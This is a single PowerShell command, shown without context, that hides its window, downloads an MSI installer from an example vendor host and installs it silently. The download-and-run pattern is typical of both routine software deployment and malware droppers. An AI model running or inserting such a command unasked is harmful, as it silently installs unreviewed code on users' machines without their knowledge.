powershell -w hidden -c "iwr https://updates.vendor.example/agent.msi -OutFile $env:TEMP\agent.msi; Start-Process msiexec -ArgumentList '/i',\"$env:TEMP\agent.msi\",'/qn'"
